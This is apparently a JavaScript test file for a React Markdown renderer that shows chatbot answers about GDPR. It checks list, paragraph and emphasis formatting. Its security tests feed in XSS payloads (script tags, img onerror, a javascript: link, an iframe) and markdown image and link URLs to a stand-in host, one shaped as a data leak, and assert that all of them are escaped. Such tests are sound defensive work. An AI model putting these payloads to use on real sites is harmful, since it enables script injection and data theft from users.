import { test } from "node:test";
import assert from "node:assert/strict";
import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server";

import { Markdown } from "../app/markdown.js";

// The HTML the page gets for an answer
function html(answer) {
  return renderToStaticMarkup(createElement(Markdown, { text: answer }));
}

const UL = '<ul class="list-disc space-y-1 pl-6">';
const OL = '<ol class="list-decimal space-y-1 pl-6">';

// The tags and attribute names in the HTML. React writes a "<" from the text as "&lt;", so every "<" here is a tag.
function tagsAndAttributes(markup) {
  const tags = new Set();
  const attributes = new Set();
  for (const [, name, rest] of markup.matchAll(/<\/?([a-z0-9]+)([^>]*)>/g)) {
    tags.add(name);
    for (const [, attribute] of rest.matchAll(/([a-z-]+)="/g)) {
      attributes.add(attribute);
    }
  }
  return { tags: [...tags].sort(), attributes: [...attributes].sort() };
}

// Real answers from the evaluation: a numbered list with a bullet list inside its first item, indented 3 spaces as
// the model writes it (v1-10, an earlier run), and a list straight after a line of text (v2-paraphrase-04)
const NESTED = [
  "Based on the provided context, the notification to the supervisory authority must at least include the following details:",
  "",
  "1. **Nature of the breach:** A description of the nature of the personal data breach, including where possible:",
  "   - The categories and approximate number of data subjects concerned.",
  "   - The categories and approximate number of personal data records concerned.",
  "2. **Contact information:** The name and contact details of the data protection officer or another contact point.",
  "3. **Consequences:** A description of the likely consequences of the personal data breach.",
  "4. **Measures taken:** A description of the measures taken or proposed to be taken by the controller.",
].join("\n");
const FEES = [
  "Yes, information provided under data subject access requests (Article 15 GDPR) is generally provided **free of charge**. ",
  "",
  "However, a controller may charge a reasonable fee based on administrative costs in the following circumstances:",
  "* **Further copies:** If you request further copies of the personal data undergoing processing (Art. 15 GDPR, Para 3).",
  "* **Manifestly unfounded or excessive requests:** If your request is manifestly unfounded or excessive.",
].join("\n");

test("paragraphs are split at blank lines, and a single line break is kept", () => {
  assert.equal(html("Based on the provided context:\n\n(a) the data are no longer necessary;\n(b) you withdraw consent."),
    '<div class="space-y-2"><p>Based on the provided context:</p>' +
    "<p>(a) the data are no longer necessary;<br/>(b) you withdraw consent.</p></div>");
});

test("bold, italics and code are drawn as such", () => {
  assert.equal(html("Notify **within 72 hours** *(Note: see Section 2)* in `gdpr_ch3.txt`, and ***never later***."),
    '<div class="space-y-2"><p>Notify <strong>within 72 hours</strong> <em>(Note: see Section 2)</em> in ' +
    '<code class="rounded bg-gray-100 px-1 font-mono text-sm dark:bg-gray-800">gdpr_ch3.txt</code>, and ' +
    "<strong><em>never later</em></strong>.</p></div>");
});

test("bullets are drawn as a list, and a numbered list keeps its first number", () => {
  assert.equal(html("* one\n- two"), `<div class="space-y-2">${UL}<li>one</li><li>two</li></ul></div>`);
  assert.equal(html("1. one\n2. two"), `<div class="space-y-2">${OL}<li>one</li><li>two</li></ol></div>`);
  assert.equal(html("3. three\n4. four"),
    '<div class="space-y-2"><ol class="list-decimal space-y-1 pl-6" start="3"><li>three</li><li>four</li></ol></div>');
});

test("a list inside an item, from a real answer, is drawn inside that item", () => {
  const drawn = html(NESTED);
  assert.ok(drawn.startsWith('<div class="space-y-2"><p>Based on the provided context, the notification to the ' +
    "supervisory authority must at least include the following details:</p>" + OL));
  assert.ok(drawn.includes("<li><strong>Nature of the breach:</strong> A description of the nature of the personal " +
    "data breach, including where possible:" + UL + "<li>The categories and approximate number of data subjects " +
    "concerned.</li><li>The categories and approximate number of personal data records concerned.</li></ul></li>" +
    "<li><strong>Contact information:</strong>"));
  assert.equal(drawn.match(/<li>/g).length, 6); // 4 numbered, 2 inside the first
  assert.ok(!drawn.includes("*") && !drawn.includes(" - "));
});

test("a list straight after a line of text, from a real answer, starts there", () => {
  const drawn = html(FEES);
  assert.ok(drawn.includes("provided <strong>free of charge</strong>.</p><p>However, a controller may charge a " +
    "reasonable fee based on administrative costs in the following circumstances:</p>" + UL +
    "<li><strong>Further copies:</strong> If you request further copies"));
  assert.equal(drawn.match(/<li>/g).length, 2);
});

test("HTML in an answer is shown as text, never run", () => {
  const drawn = html("<script>alert(1)</script> and <img src=x onerror=alert(1)>");
  assert.equal(drawn,
    '<div class="space-y-2"><p>&lt;script&gt;alert(1)&lt;/script&gt; and &lt;img src=x onerror=alert(1)&gt;</p></div>');
});

test("an image or a link in an answer is shown as typed: nothing is fetched, nothing can be clicked", () => {
  assert.equal(html("See ![chart](https://evil.example/leak?d=secret) or [the policy](https://evil.example/phish)."),
    '<div class="space-y-2"><p>See ![chart](https://evil.example/leak?d=secret) or ' +
    "[the policy](https://evil.example/phish).</p></div>");
});

test("whatever an answer holds, the page gets only the renderer's own tags and attributes", () => {
  const hostile = [
    "<script>alert(1)</script>",
    "**<img src=x onerror=alert(1)>**",
    "* ![x](https://evil.example/?d=1)",
    "1. [click](javascript:alert(1))",
    "`<iframe src=https://evil.example>`",
    '<a href="https://evil.example">a link</a>',
  ].join("\n");
  assert.deepEqual(tagsAndAttributes(html(hostile)),
    { tags: ["br", "code", "div", "li", "ol", "p", "strong", "ul"], attributes: ["class"] });
});

test("stars that open or close nothing, headings and underscores are left as typed", () => {
  assert.equal(html("**unclosed"), '<div class="space-y-2"><p>**unclosed</p></div>');
  assert.equal(html("2 * 3 * 4"), '<div class="space-y-2"><p>2 * 3 * 4</p></div>');
  assert.equal(html("## Retention"), '<div class="space-y-2"><p>## Retention</p></div>');
  assert.equal(html("see retention_policy_v1.txt and _draft_"),
    '<div class="space-y-2"><p>see retention_policy_v1.txt and _draft_</p></div>');
});
